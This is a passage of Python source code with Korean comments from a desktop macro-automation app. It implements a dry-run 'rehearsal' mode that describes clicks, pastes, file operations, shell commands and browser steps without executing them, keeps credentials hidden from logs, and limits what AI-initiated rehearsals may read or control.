        """리허설 기록에 반복의 회차 구분 줄("— 날짜 4번 · 2/4회차 —")을 넣는다. 반복이 줄을 이어 붙여서
        "이 세 줄이 4번 돌았나"를 줄 수를 세어 확인해야 했다(처음 쓰는 사람 시험 2026-11-21, 두 사람 모두).
        실제로 두 번 이상 도는 것에만 붙인다: N번은 N이 2 이상, 목록은 항목 2개 이상, 시간 지정·무한은 늘.
        지난 회차에 아무 줄도 안 나왔으면(빈 사이클 등) 건너뛴다 - 구분 줄만 끝없이 쌓이지 않게."""
        if not self.dry_run:
            return
        if mode == "count":
            try:
                total_n = float(total)
            except (TypeError, ValueError, OverflowError):
                return
            if not math.isfinite(total_n) or total_n <= 1:
                return
            shown = int(total_n) if total_n.is_integer() else total_n
            text = f"— {what} {shown}번 · {done + 1}/{shown}회차 —"
        elif mode == "for_each":
            if not isinstance(total, int) or total <= 1:
                return
            text = f"— {what} 목록 {total}개 · {done + 1}/{total}번째 —"
        elif mode in ("duration", "infinite"):
            text = f"— {what} · {done + 1}회차 —"
        else:
            return
        seen = getattr(self, "_dry_run_marker_seen", None)
        if seen is None:
            seen = self._dry_run_marker_seen = {}
        emitted = getattr(self, "_dry_run_emitted", 0)
        if done > 0 and seen.get(key) == emitted:
            return
        seen[key] = emitted
        self._emit_dry_run("log", text, round=True)
        # 질문 창에도 지금 몇 번째인지 붙인다 - 로그에만 있어 '아니오'를 몇 번 눌렀는지 세야 했다(2026-11-22 14차 b).
        if key[0] != "global":                # 전체 반복은 질문 앞의 '[전체 반복 N회차]'가 이미 말한다
            self._dry_run_last_round = text.strip("— ").strip()

    def _dry_run_tick(self):
        """Counts one simulated action step; auto-stops the rehearsal past DRY_RUN_MAX_STEPS so an
        infinite/duration-based loop (which has no real wait time to throttle it in dry-run) can't
        flood the log or hang. Returns False if the run was just stopped."""
        self.dry_run_step_count += 1
        if self.dry_run_step_count > DRY_RUN_MAX_STEPS:
            # 화면에는 일반 로그처럼 보여도, 외부 실행기는 끝까지 검증한 완료와
            # 안전 상한에서 잘린 중단을 구분해야 한다.
            self._emit_dry_run("limit", f"⚠️ 리허설 최대 {DRY_RUN_MAX_STEPS}단계에 도달해 자동으로 정지합니다 (무한 반복 감지).")
            self.stop_macro()
            return False
        return True

    def _describe_action_for_dry_run(self, action):
        atype = action.get("type")
        name = action.get("name")
        coords = self._normalized_action_coords(action)

        def 보여줄글자(value):
            """리허설 설명에 쓸 글자. **변수는 펼치고 자격증명은 그대로 둔다.**

            리허설은 "실제로 하기 전에 확인하는" 자리다. 지울 파일이 `${폴더}/임시.txt`로
            보이면 정작 어느 파일인지 확인할 수 없어 리허설의 뜻이 사라진다 - 붙여넣기는
            이미 같은 이유로 펼쳐서 보여주고 있었고(바로 위), 나머지만 안 펼쳤다.

            자격증명은 펼치지 않는다. 설명은 화면과 실행 로그에 남는 글자다."""
            try:
                return self._expand_placeholders(value or "", allow_secrets=False)
            except Exception:
                return "" if value is None else str(value)

        if atype in ("single", "right", "middle"):
            label_map = {"single": "🖱 좌클릭", "right": "🖱 우클릭", "middle": "🖱 휠 클릭"}
            xy = f"({int(coords[0][0])}, {int(coords[0][1])})" if coords else ""
            base = f"{label_map.get(atype, atype)} {xy}"
            if atype == "single" and action.get("double") is True:
                base = f"🖱 더블클릭 {xy}"
        elif atype in ("scroll_up", "scroll_down"):
            base = f"↕️ 스크롤 {'위로' if atype == 'scroll_up' else '아래로'} ({action.get('scroll_amount', 3)}틱)"
        elif atype == "key_down":
            modifiers = action.get("modifiers", [])
            key_val = action.get("key", "")
            combo = "+".join(list(modifiers) + [key_val]) if modifiers and key_val else key_val
            base = f"⌨️ 키보드 입력: {combo}"
        elif atype == "paste":
            if action.get("source") == "file":
                import os as _os
                base = f"📋 파일 내용 붙여넣기: {_os.path.basename(보여줄글자(action.get('path')))}"
            else:
                # 리허설은 "실제로 넣기 전에 확인하는" 자리다. `${변수}`가 무엇으로 바뀌는지
                # 여기서 보여주지 않으면, 확인할 수 있는 시점은 이미 남의 창에 들어간 뒤다.
                # 자격증명은 펼치지 않는다(allow_secrets=False) - 로그로 새면 그 자체가 사고다.
                # 아직 값이 빈 변수(리허설은 '변수에 값 저장'을 실제로 하지 않는다)는 빈칸 대신 ${이름} 그대로 보인다 - 예전엔
                # '" 출근 체크"'처럼 날짜 자리가 비어 날짜가 안 들어가는 줄 알았다(2026-11-08 처음 쓰는 사람 시험).
                raw_text = action.get("text") or ""
                pending = [n for n in dict.fromkeys(re.findall(r"\$\{([^{}]+)\}", raw_text))
                           if n in self.variables and self.variables.get(n) in (None, "")]
                for n in pending:
                    raw_text = raw_text.replace("${" + n + "}", "\x00" + n + "\x01")
                preview = self._expand_placeholders(raw_text, allow_secrets=False).replace("\n", "⏎")
                preview = preview.replace("\x00", "${").replace("\x01", "}")
                preview = shown_text(preview)
                base = f"📋 텍스트 붙여넣기: \"{preview}\"" if preview else "📋 텍스트 붙여넣기"
                if pending:
                    base += " (리허설: 실행할 때 값을 입력합니다)"
        elif atype == "launch":
            import os as _os
            _p = action.get("path", "")
            _a = action.get("args", "")
            base = f"▶️ 프로그램 실행: {_os.path.basename(_p) or _p}" + (f" {_a}" if _a else "")
            try:
                _w = float(action.get("wait_window") or 0)
            except (TypeError, ValueError):
                _w = 0.0
            if _w > 0:
                _t = action.get("wait_title") or ""
                base += (f" → {'‘' + _t + '’ 창' if _t else '새 창'}이 표시될 때까지 최대 {_w:g}초 대기"
                         f"(리허설은 켜지 않아 건너뜀)")
        elif atype == "browser":
            op_labels = self.BROWSER_OP_LABELS
            op = action.get("op") or "click"
            # 관리형(Ornel이 여는 Edge)·앱 안 브라우저는 선택자 대신 찾는 이름을 쓴다.
            target = (action.get("target_value") if action.get("backend") in ("managed", "app")
                      else action.get("selector"))
            where = 보여줄글자(action.get("url") if op == "goto" else target)
            if op == "eval":
                # 스크립트 실행에는 대상이 없다. 스크립트 글은 길고 무엇을 하는지 드러나지 않으므로
                # 보이지 않고, 사용자가 붙인 이름 → 결과를 담을 변수 → "이름 없는 스크립트" 순으로 쓴다.
                var_name = str(action.get("var_name") or "").strip()
                where = name or (f'결과를 변수 "{var_name}"에 저장하는 스크립트' if var_name else "이름 없는 스크립트")
                name = None   # 이름을 이미 썼으니 끝에 " — 이름"을 또 붙이지 않는다
            base = f"🌐 브라우저 {op_labels.get(op, op)}: {where or ''}"
            # 브라우저는 남의 서버에 글을 올리거나 결제를 누를 수도 있다. 리허설이 그걸
            # 진짜로 하면 "실제로 하기 전에 확인하는 자리"라는 약속이 깨진다.
            # 사람이 시작한 리허설만 예외다 - Ornel 브라우저에서 설정한 만큼 해 본다(_dry_run_browser_step).
            if self._rehearsal_web_plan(action)[0] is None:
                base += self._NOT_IN_REHEARSAL
        elif atype == "window_ctl" and action.get("op") == "wait":
            # 리허설은 기다리지 않는다 - 대신 지금 그 창이 있는지 본다(창 안에서 사이클의 리허설 기록과 같은 말투).
            title = 보여줄글자(action.get("title_pattern")).strip()
            process = 보여줄글자(action.get("process_name")).strip()
            wait = self._window_wait_seconds(action)
            base = (f"⏳ ‘{title or process or '대상 미지정'}’ 창이 표시될 때까지 대기 (최대 {wait:g}초) — "
                    f"{self._rehearsal_window_now(title, process, wait, action.get('on_error'))} (리허설은 대기하지 않습니다)")
        elif atype == "window_ctl":
            op_labels = {"minimize": "최소화", "maximize": "최대화", "restore": "복원",
                         "focus": "맨 앞으로", "move": "위치·크기 변경"}
            target_labels = {"foreground": "현재 맨 앞 창", "bound": "이 사이클에 연결된 창"}
            target = action.get("target") or "match"
            if target == "match":
                parts = [p for p in (action.get("title_pattern"),
                                     action.get("process_name")) if p]
                described = " · ".join(parts) or "대상 미지정"
            else:
                described = target_labels.get(target, target)
            base = (f"🪟 창 {op_labels.get(action.get('op'), action.get('op') or '?')}:"
                    f" {described} (리허설에서는 변경하지 않습니다)")
        elif atype == "process_ctl":
            op_labels = {"running": "실행 중인지 확인", "wait_exit": "끝날 때까지 대기",
                         "kill": "강제 종료"}
            op = action.get("op") or "running"
            base = (f"⚙️ 프로그램 {op_labels.get(op, op)}: "
                    f"{action.get('process_name', '')}")
            if op == "kill":
                # 강제 종료는 저장하지 않은 내용을 날린다. 리허설이 그걸 진짜로 하면
                # "실제로 하기 전에 확인하는 자리"라는 약속이 깨진다.
                base += " (리허설에서는 종료하지 않습니다)"
            elif op == "wait_exit":
                base += " (리허설에서는 대기하지 않습니다)"
        elif atype == "screenshot":
            area_labels = {"screen": "화면 전체", "region": "지정한 영역",
                           "window": "연결된 창"}
            area = area_labels.get(action.get("area"), "화면 전체")
            base = f"📸 화면 저장 ({area}): {보여줄글자(action.get('path'))}"
            base += " (리허설에서는 저장하지 않습니다)"
        elif atype == "notify":
            message = 보여줄글자(action.get("message"))
            message = shown_text(message)
            base = f"🔔 알림: \"{message}\""
            if action.get("desktop"):
                base += " [PC 화면]"
            # 리허설에서 진짜 Discord/Telegram 메시지가 날아가면 안 된다 - 트리거 알림과
            # 변수 정체 알림이 이미 지키고 있는 원칙과 같다.
            base += " (리허설에서는 전송하지 않습니다)"
        elif atype == "file_op":
            import os as _os
            op_labels = self.FILE_OP_LABELS
            op = action.get("op") or "exists"
            base = f"📁 파일 {op_labels.get(op, op)}: {보여줄글자(action.get('path'))}"
            if action.get("dest"):
                base += f" → {보여줄글자(action['dest'])}"
            if op == "delete":
                base += " (영구 삭제)" if action.get("permanent") else " (휴지통)"
            # 파일을 지우거나 덮어쓰는 것은 되돌릴 수 없다. 리허설이 그걸 진짜로 하면
            # "실제로 하기 전에 확인하는 자리"라는 약속이 깨진다.
            if op not in ("exists", "read", "list", "size"):
                base += " (리허설에서는 실행하지 않습니다)"
            elif getattr(self, "rehearsal_origin", "agent") != "human":
                base += " (AI가 시작한 리허설에서는 읽지 않습니다)"     # _rehearsal_file_read - 사람이 누른 리허설만 읽는다
        elif atype == "run_command":
            command = 보여줄글자(action.get("command"))
            command = shown_text(command)
            shell = command_shells.LABELS.get(action.get("shell") or "powershell", "?")
            base = f"🖥 명령 실행 ({shell}): {command}"
            # 명령은 파일을 지우거나 메일을 보낼 수도 있다. 리허설이 그걸 진짜로 하면
            # "실제로 누르기 전에 확인하는" 자리라는 약속이 깨진다.
            base += " (리허설에서는 실행하지 않습니다)"
        elif atype == "ai_task":
            text = " ".join(보여줄글자(action.get("prompt")).split())
            text = shown_text(text)
            who = judgment.EXECUTOR_LABELS.get(action.get("provider"), "?")
            # 글이 AI 회사로 나가고, AI가 폴더 안 파일을 고칠 수 있다 - 리허설은 보내지 않는다.
            base = f"🤖 AI에게 작업 요청 ({who}): {text} (리허설에서는 전송하지 않습니다)"
        elif atype == "drag":
            if len(coords) >= 2:
                base = f"🖐 드래그 ({int(coords[0][0])}, {int(coords[0][1])}) → ({int(coords[1][0])}, {int(coords[1][1])})"
            else:
                base = "🖐 드래그"
        elif atype in ("multi", "record"):
            kind_label = "화면 녹화 재생" if atype == "record" else "다중 클릭"
            base = f"🎬 {kind_label} ({len(coords)}개 포인트)"
        elif atype == "find_click":
            cm = "찾은 대상 전체" if action.get("click_mode") == "all" else "가장 일치하는 1개"
            btn_map = {"left": "좌클릭", "right": "우클릭", "middle": "휠 클릭"}
            btn_kr = btn_map.get(action.get("click_button", "left"), "좌클릭")
            if action.get("target_type", "image") == "text":
                txts = self._get_condition_texts(action)
                joined = ", ".join(f'"{t}"' for t in txts) if txts else ""
                base = f"🔍 찾아 {btn_kr} (텍스트 {joined}, {cm})"
            else:
                base = f"🔍 찾아 {btn_kr} (이미지 {len(self._get_condition_images(action))}개, {cm})"
            if action.get("repeat_mode") == "duration":
                base += f" [{action.get('repeat_duration', 10)}{action.get('repeat_duration_unit', 's')} 동안 반복]"
        elif atype == "capture_value":
            source_labels = {"clipboard": "클립보드", "screen_text": "화면 텍스트(OCR)",
                             "timestamp": "현재 시각", "literal": "직접 입력한 텍스트",
                             "qr": "QR 코드", "barcode": "바코드"}
            source = source_labels.get(action.get("source"), action.get("source") or "?")
            base = f"📥 변수에 값 저장: {source} → 변수 \"{action.get('var_name', '?')}\""
            # 리허설은 화면을 읽지 않으므로 변수 값이 실제로 바뀌지 않는다. 그 말을 안 하면
            # 뒤따르는 조건이 왜 리허설에서만 다르게 흐르는지 알 수 없다.
            base += " (리허설에서는 값을 실제로 저장하지 않습니다)"
        elif atype == "text_edit":
            op_labels = {"trim": "앞뒤 공백 제거", "upper": "대문자로", "lower": "소문자로",
                         "replace": "변경", "extract": "정규식으로 추출",
                         "number": "숫자만 추출", "substring": "잘라내기",
                         "split": "분리", "length": "글자 수", "count": "개수 세기"}
            op = op_labels.get(action.get("op"), action.get("op") or "?")
            base = f"✂️ 텍스트 가공: {op} → 변수 \"{action.get('var_name', '?')}\""
            # 재료가 대개 OCR로 담은 값인데 리허설은 화면을 읽지 않는다(변수에 값 저장 참고).
            # 그 상태로 실제 계산까지 해버리면 "찾는 것이 없습니다"가 뜨면서 멀쩡한
            # 매크로의 리허설이 실패한 것처럼 보인다.
            base += " (리허설에서는 값을 실제로 변경하지 않습니다)"
        elif atype == "close_window":
            target_labels = {"foreground": "현재 맨 앞 창", "bound": "이 사이클에 연결된 창"}
            target = action.get("target") or "match"
            if target == "match":
                parts = [p for p in (보여줄글자(action.get("title_pattern")),
                                     보여줄글자(action.get("process_name"))) if p]
                described = " · ".join(parts) or "대상 미지정"
            else:
                described = target_labels.get(target, target)
            base = f"🪟 창 닫기: {described} (리허설에서는 닫지 않습니다)"
        elif atype == "ui_element":
            import ui_elements
            verb = "값 입력" if action.get("op") == "set_value" else "누르기"
            base = f"🧩 앱 요소 {verb}: {ui_elements.describe(action)} (리허설에서는 찾거나 누르지 않습니다)"
        else:
            base = f"액션 실행 ({atype})"

        if action.get("coord_space") == "relative":
            # 리허설은 창을 해석하지 않으므로 좌표가 창 기준 원시값 그대로다 - 표시로 구분해준다.
            base += " [창 기준]"
        if action.get("input_mode") == "background":
            base += " [배경 입력]"

        return f"{base} — {name}" if name else base

    def _describe_condition_for_dry_run(self, cond):
        c_type = cond.get("cond_type", "image")
        name = cond.get("name")
        if c_type == "image":
            imgs = self._get_condition_images(cond)
            if len(imgs) >= 2:
                mode_kr = "전부" if cond.get("match_mode") == "all" else "하나라도"
                base = f"🖼 이미지 조건 ({len(imgs)}개 중 {mode_kr}, 유사도 임계값 {cond.get('threshold', 0.8)})"
            else:
                base = f"🖼 이미지 조건 (유사도 임계값 {cond.get('threshold', 0.8)})"
        elif c_type == "text":
            txts = self._get_condition_texts(cond)
            if len(txts) >= 2:
                mode_kr = "전부" if cond.get("match_mode") == "all" else "하나라도"
                joined = ", ".join(f'"{t}"' for t in txts)
                base = f"📝 텍스트 조건: {len(txts)}개 중 {mode_kr} ({joined})"
            else:
                base = f"📝 텍스트 조건: \"{txts[0] if txts else ''}\""
        elif c_type == "variable":
            _op = cond.get('var_operator', '==')
            if _op in ("empty", "not_empty"):
                base = f"🔢 변수 조건: {cond.get('var_name', '')}이(가) {'비어 있음' if _op == 'empty' else '비어 있지 않음'}"
            else:
                base = f"🔢 변수 조건: {cond.get('var_name', '')} {_op} {cond.get('var_value', 0)}"
        elif c_type == "signal":
            _kr = {"ok": "완료", "error": "오류", "any": "완료 또는 오류"}.get(
                cond.get("signal_expect", "ok"), "완료")
            base = f"📨 프로그램 신호: '{cond.get('signal_name', '')}' {_kr}"
        elif c_type == "agent":
            base = f"🤖 AI 판단: {cond.get('agent_prompt') or '이 조건이 충족되었습니까?'}"
            fixed = self._fixed_judgment(cond)
            if fixed is not None and not fixed[2]:
                base += f" (📌 고정한 답: {judgment.answer_label(fixed[0], fixed[1], judgment.choices_of(cond))})"
        elif c_type == "time":
            # 예전엔 '조건 (time)'처럼 영어 종류 이름이 그대로 나왔다(2026-11-08 처음 쓰는 사람 시험).
            when = f"{weekday_label(time_condition_weekdays(cond))} " if cond.get("time_mode") == "daily" else (
                f"{cond.get('scheduled_date')} " if cond.get("scheduled_date") else "")
            base = f"⏰ 시간 조건: {when}{cond.get('scheduled_time') or ''}".rstrip()
        else:
            base = f"조건 ({c_type})"
        # 그림·글자 조건은 어느 창 안에서 찾는지도 쓴다 - 리허설 질문이 "텍스트 조건: '전송 완료'"뿐이라 메모장 안인지 몰랐다(2026-11-23 18차 a).
        sw = search_window_of(cond)
        if sw:
            base += f" · ‘{str(sw.get('title_pattern') or '').strip()}’ 창 안"
        return f"{base} — {name}" if name else base

    # 단계가 결과를 담는 변수 칸. 리허설에서는 그 단계를 하지 않으므로 그 변수는 옛 값 그대로 남는다.
    _REHEARSAL_WRITES_VARIABLE = ("var_name", "output_var", "exit_code_var")

    def _warn_rehearsal_stale_variable(self, cond, var_name):
        """리허설이 건너뛴 단계의 결과 변수로 조건을 판단할 때 한 번 알린다(3차 점검 D12). 예전엔 화면 읽기·변수에 값 저장·
        명령 같은 단계를 건너뛴 뒤 그 결과 변수의 **옛 값**으로 뒤 분기를 정하면서 아무 말이 없어, 리허설이 보여 준
        길이 실제 실행과 달랐다."""
        unfilled = getattr(self, "_rehearsal_unfilled", None)
        if not unfilled or var_name not in unfilled:
            return
        noted = self.__dict__.setdefault("_rehearsal_stale_noted", set())
        if var_name in noted:
            return
        noted.add(var_name)
        found, value = self._runtime_lookup(var_name)
        shown = self.format_variable_value(value) if found else "없음"
        self._emit_dry_run(
            "log", f"⚠️ 조건 '{cond.get('name') or ''}'은(는) 리허설에서 건너뛴 액션이 값을 저장하는 변수 '{var_name}'로 판단합니다 — "
                   f"현재 값({shown})으로 정했을 뿐, 실제 실행에서는 결과가 다를 수 있습니다")

    def _rehearsal_window_now(self, title, process, wait, on_error):
        """리허설 기록용: 기다릴 창이 지금 있는지(보기만 한다 - 앞으로 가져오거나 옮기지 않는다)."""
        if not title and not process:
            return "기다릴 창의 제목이나 프로그램 이름이 비어 있습니다"
        try:
            count = len(window_utils.find_shown_windows(title, process or None, exclude_pid=os.getpid()))
        except Exception:
            return "지정한 창이 있는지 확인하지 못했습니다"
        if count:
            return "현재 지정한 창이 있습니다 — 실제 실행에서는 바로 다음 액션을 실행합니다"
        then = {"stop": "정지합니다", "ask": "어떻게 할지 확인합니다"}.get(on_error, "실패로 기록하고 계속합니다")
        return f"현재 지정한 창이 없습니다 — 실제 실행이면 {wait:g}초 대기한 뒤에도 없을 때 {then}"

    # 리허설 설명 끝의 "실제로 담지/바꾸지 않습니다" - 리허설에서도 계산한 값이면 떼고 담은 값을 보인다.
    _REHEARSAL_NOT_STORED_NOTES = (" (리허설에서는 값을 실제로 저장하지 않습니다)",
                                   " (리허설에서는 값을 실제로 변경하지 않습니다)")

    def _rehearsal_knows_all(self, text):
        """글 안의 `${이름}`이 전부 지금 아는 값인가. 비밀, 리허설이 건너뛴 단계가 채울 변수, 없는 이름이 하나라도 있으면 False."""
        unfilled = getattr(self, "_rehearsal_unfilled", None) or ()
        for match in PLACEHOLDER_RE.finditer("" if text is None else str(text)):
            name = match.group(1).strip()
            if name.startswith(SECRET_PREFIX) or name in self._run_secret_inputs or name in unfilled:
                return False
            if not self._runtime_lookup(name)[0]:
                return False
        return True

    def _rehearsal_pure_value(self, action):
        """리허설에서도 계산해 담을 수 있으면 (변수, 값), 아니면 None.

        **바깥을 건드리지 않는 두 가지만**: 📥 변수에 값 저장의 '직접 입력한 글자'와, 재료가 모두 아는 값인 ✂️ 텍스트 가공.
        화면·클립보드·파일·명령·네트워크를 읽는 출처는 여기 오지 않는다. 비밀(`${비밀:…}`·비밀 입력)이 섞였거나,
        리허설이 건너뛴 단계(화면 읽기 등)가 채울 변수를 쓰거나, 손질이 '찾는 것이 없음'·오류로 끝나면 None -
        예전처럼 담지 않고 넘어간다(OCR 값이 없는 리허설에서 손질이 실패한 것처럼 보이지 않게, 실패 기록도 남기지 않는다)."""
        atype = action.get("type")
        var_name = str(action.get("var_name") or "").strip()
        if atype == "file_op":
            return self._rehearsal_file_read(action, var_name)
        if not var_name or atype not in ("capture_value", "text_edit"):
            return None
        label = action.get("name") or ("변수에 값 저장" if atype == "capture_value" else "텍스트 가공")
        if atype == "capture_value":
            if action.get("source") != "literal":
                return None
            raw = action.get("value") or ""
            if not self._rehearsal_knows_all(raw):
                return None
            return var_name, self._expand_placeholders(raw, label=label, allow_secrets=False)
        op = action.get("op") or "trim"
        if op not in self._TEXT_OPS:
            return None
        if not all(self._rehearsal_knows_all(action.get(key))
                   for key in ("source_text", "find", "replace_with", "pattern")):
            return None
        source = self._expand_placeholders(action.get("source_text") or "", label=label)
        if len(source) > self.TEXT_MAX_INPUT:
            return None
        try:
            value, matched = self._apply_text_op(op, source, action)
        except Exception:
            return None
        return (var_name, value) if matched else None

    def _rehearsal_file_read(self, action, var_name):
        """📁 읽기만 하는 파일 작업(있는지·크기·읽기·목록)을 리허설에서도 실제로 읽어 (변수, 값). 못 하면 None.

        명단 파일로 도는 '목록마다 반복'이 리허설에서 한 바퀴만 보여, 몇 명에게 적힐지 확인할 수 없었다(2026-11-22 처음 쓰는
        사람 시험 14차 a). 파일을 바꾸지 않는다. **앱 창에서 사람이 누른 리허설만**(rehearsal_origin) - 연결된 AI의 리허설은
        허락 없이 돌 수 있어, 리허설로 아무 파일이나 읽어 가지 못하게 읽지 않는다. 경로에 비밀·모르는 변수가 있어도 읽지 않는다."""
        import os
        op = action.get("op") or "exists"
        if (not var_name or op not in self.FILE_OPS_RETURN_VALUE
                or getattr(self, "rehearsal_origin", "agent") != "human"
                or not self._rehearsal_knows_all(action.get("path"))):
            return None
        label = action.get("name") or "파일·폴더 작업"
        try:
            raw = self._expand_placeholders(action.get("path") or "", label=label, allow_secrets=False).strip()
            path = self.resolve_user_path(raw) if raw else ""
            if not path or not os.path.isabs(path):
                return None
            return var_name, self._apply_file_op(op, path, "", action, label)
        except Exception:
            return None      # 없는 파일 등 - 실제 실행의 실패 처리(계속/정지/묻기)는 리허설이 흉내 내지 않는다

    def _rehearsal_computed_label(self, label, var_name, why="바깥을 변경하지 않는 값이라 리허설에서도 저장합니다"):
        for note in self._REHEARSAL_NOT_STORED_NOTES:
            label = label.replace(note, "")
        shown = self.format_variable_value(self.variables.get(var_name)).replace("\n", ", ").rstrip(", ")
        shown = shown_text(shown)
        return f"{label} = \"{shown}\" ({why})"

    def _dry_run_simulate_action(self, action):
        """Dry-run replacement for _execute_single_action's real pyautogui/keyboard dispatch.
        Reuses the exact same per-action loop_mode/loop_count/loop_duration repeat shape (see the
        real implementation above) so the user sees the correct number of simulated repeats, but
        logs a description instead of touching the screen and waits a short fixed delay instead of
        the action's real interval."""
        action_loop_mode, action_loop_count, action_loop_duration = (
            self._action_loop_settings(action))

        action_start_time = self._now()
        action_run_count = 0
        label = self._describe_action_for_dry_run(action)
        if action.get("type") == "launch":
            self._rehearsal_launched = True
        computed = self._rehearsal_pure_value(action)
        if computed is not None:
            # 직접 적은 글자·이미 아는 값의 텍스트 가공은 화면·클립보드·파일을 건드리지 않는 계산이라 리허설에서도 담는다 -
            # 뒤의 '목록마다 반복'이 실제 항목 수만큼 돈다(처음 쓰는 사람 시험 9차: "한 바퀴만"이라 4바퀴를 확인 못 함).
            # 리허설이 끝나면 시작 전 값으로 돌아간다(_restore_dry_run_variables).
            var_name, value = computed
            self.variables[var_name] = value
            self._remember_dry_run_variable_output(var_name)
            self._mark_variable_changed(var_name)
            getattr(self, "_rehearsal_unfilled", set()).discard(var_name)
            self.__dict__.setdefault("_rehearsal_fillers", {}).pop(var_name, None)
            label = (self._rehearsal_computed_label(label, var_name, "읽기만 하는 파일 작업이라 리허설에서도 읽습니다")
                     if action.get("type") == "file_op" else self._rehearsal_computed_label(label, var_name))
        elif action.get("type") != "browser":
            # 리허설은 이 단계를 실제로 하지 않는다 - 이 단계가 채울 변수는 지금 값 그대로 남는다(_warn_rehearsal_stale_variable).
            for key in self._REHEARSAL_WRITES_VARIABLE:
                name = str(action.get(key) or "").strip()
                if name:
                    getattr(self, "_rehearsal_unfilled", set()).add(name)
                    # 목록마다 반복이 "어느 단계가 이 목록을 채우는지" 말할 수 있게 적어 둔다.
                    self.__dict__.setdefault("_rehearsal_fillers", {})[name] = (
                        str(action.get("name") or "").strip() or label.split(" (")[0])

        # 리허설은 "실제로 누르기 전에 확인하는" 자리다. 좌표가 화면 밖인 것을 여기서
        # 알려주지 않으면, 정작 알게 되는 시점은 엉뚱한 곳을 누른 뒤가 된다.
        # 창 기준 좌표는 리허설이 창을 해석하지 않으므로(위 [창 기준] 표시 참고) 건너뛴다.
        if (action.get("coord_space") != "relative"
                and action.get("type") in self._COORD_ACTION_TYPES):
            self._warn_if_coords_offscreen(action, self._normalized_action_coords(action))

        while self.is_running and self.dry_run:
            if action_loop_mode == "duration" and self._now() - action_start_time >= action_loop_duration:
                break
            if action_loop_mode == "count" and action_run_count >= action_loop_count:
                break
            if action_loop_mode == "once" and action_run_count >= 1:
                break

            if not self._dry_run_tick():
                return

            suffix = f" ({action_run_count + 1}/{action_loop_count}회)" if action_loop_mode == "count" and action_loop_count > 1 else ""
            if action.get("type") == "browser":
                self._dry_run_browser_step(action, suffix)
            else:
                self._emit_dry_run("log", f"{label}{suffix}{self._dry_run_wait_note(action)}")
            self._sleep_with_check(DRY_RUN_STEP_DELAY, False)

            action_run_count += 1

    def _dry_run_wait_note(self, action):
        """리허설 줄 끝에 붙는 '⏱ 뒤에 2초 대기'. 리허설은 대기를 기다리지 않고 넘어가는데, 기록에 대기가 전혀 안 나와
        '3초 기다렸다가'를 넣었는지 확인할 수 없었다(처음 쓰는 사람 시험 r3b#23·r4#17). 엔진이 실제로 쓸 값과 같은 규칙으로
        읽는다(_calculate_action_wait_time). 처음 한 번은 리허설이 기다리지 않는다는 것도 말한다."""
        mode = action.get("interval_mode", "fixed")
        try:
            if mode == "random":
                lo = max(0.0, float(action.get("interval_min", 0.0)) * unit_to_seconds_multiplier(action.get("interval_min_unit", "s")))
                hi = max(0.0, float(action.get("interval_max", 0.0)) * unit_to_seconds_multiplier(action.get("interval_max_unit", "s")))
                if not (math.isfinite(lo) and math.isfinite(hi)) or max(lo, hi) <= 0:
                    return ""
                text = f"{min(lo, hi):g}~{max(lo, hi):g}초 무작위"
            elif mode == "fixed":
                wait = float(action.get("interval", self.interval)) * unit_to_seconds_multiplier(action.get("interval_unit", "s"))
                if not math.isfinite(wait) or wait <= 0:
                    return ""
                text = f"{wait:g}초"
            else:
                text = "회차마다 달라지는 시간"
        except (TypeError, ValueError, OverflowError):
            return ""
        self._dry_run_note_waits_skipped()
        return f" · ⏱ 뒤에 {text} 대기"

    def _dry_run_note_waits_skipped(self):
        if not self.__dict__.get("_rehearsal_wait_noted"):
            self._rehearsal_wait_noted = True
            self._emit_dry_run("log", "⏱ 뒤에 N초 대기는 액션을 실행한 뒤 대기하는 시간입니다(새 액션은 기본 1초 — 변경하려면 세부 편집 → 사이클 관리에서 그 액션의 '실행 후 대기'). 리허설에서는 대기하지 않고 바로 진행합니다(실제 실행에서는 그만큼 대기합니다)")

    # 웹 단계를 실제로 실행하는 브라우저의 이름(사용자에게 보이는 말).
    _REAL_BROWSER_NAMES = {"app": "RUNNIVE 브라우저", "managed": "RUNNIVE가 여는 Edge 창", "cdp": "디버깅 브라우저"}
    # 웹 단계 리허설 결과 네 가지. 리허설 중 화면·기록에만 있고 매크로 파일에는 저장하지 않는다.
    # 색만으로 구분하지 않도록 아이콘과 글자를 함께 쓴다.
    REHEARSAL_RESULT_LABELS = {
        "verified": "✅ 실제 확인됨",    # Ornel 브라우저에서 실제로 해 봤고 성공했다(이동·읽기·확인·기다리기)
        "simulated": "🟦 시뮬레이션됨",  # 대상은 실제로 찾았고, 클릭·입력은 하지 않고 표시만 했다
        "skipped": "⏭ 건너뜀",          # 리허설에서 해 볼 수 없는 단계다(까닭을 함께 적는다)
        "failed": "⚠ 확인하지 못함",     # 대상을 못 찾았거나 페이지·이동에서 오류가 났다
    }

    def _rehearsal_web_plan(self, action):
        """리허설에서 이 웹 단계를 어떻게 할지: (Ornel 브라우저에서 해 볼 단계 또는 None, 건너뛰는 까닭).

        - **AI가 시작한 리허설은 웹 단계를 모두 건너뛴다**(rehearsal_origin). 사용자가 보는 브라우저를
          말없이 열거나 움직이지 않는다 - backend=app 단계도 마찬가지다.
        - 앱 안 브라우저 단계는 그대로 돌려준다(실제 실행과 같은 브라우저).
        - 관리형 Edge·디버깅 브라우저 단계는 설정이 켜져 있을 때 **사본**을 만들어 backend=app으로
          바꾼다. 관리형은 찾는 방식이 같아 그대로 옮기고, 디버깅 브라우저의 CSS 선택자는 실제
          실행처럼 **처음 맞는 하나**를 쓰게 한다(querySelector와 같은 뜻 - 그대로 두면 Playwright는
          여러 개가 맞을 때 실패로 본다). 원래 단계는 바꾸지 않는다.
        - 스크립트 실행(eval)은 Ornel 브라우저가 하지 않는 동작이라 건너뛴다."""
        if action.get("type") != "browser":
            return None, None
        if getattr(self, "rehearsal_origin", "agent") != "human":
            return None, "AI 리허설에서는 사용자가 보는 RUNNIVE 브라우저를 조작하지 않습니다"
        from backend.managed_browser import OPS as APP_BROWSER_OPS
        backend = action.get("backend") or "cdp"
        op = action.get("op") or "click"
        if op not in APP_BROWSER_OPS:
            return None, "스크립트 실행은 RUNNIVE 브라우저 리허설에서 지원하지 않습니다"
        if backend not in self._REAL_BROWSER_NAMES:
            return None, f"알 수 없는 브라우저 방식입니다: {backend}"
        if getattr(self, "app_browser", None) is None:
            return None, "이 실행에서는 RUNNIVE 브라우저를 사용할 수 없습니다"
        if backend == "app":
            return action, None
        if not self.rehearsal_web_in_app:
            return None, "설정에서 다른 브라우저 방식의 액션은 리허설하지 않도록 꺼 두었습니다"
        stand_in = dict(action, backend="app")
        if backend == "cdp" and op != "goto":
            selector = str(action.get("selector") or "").strip()
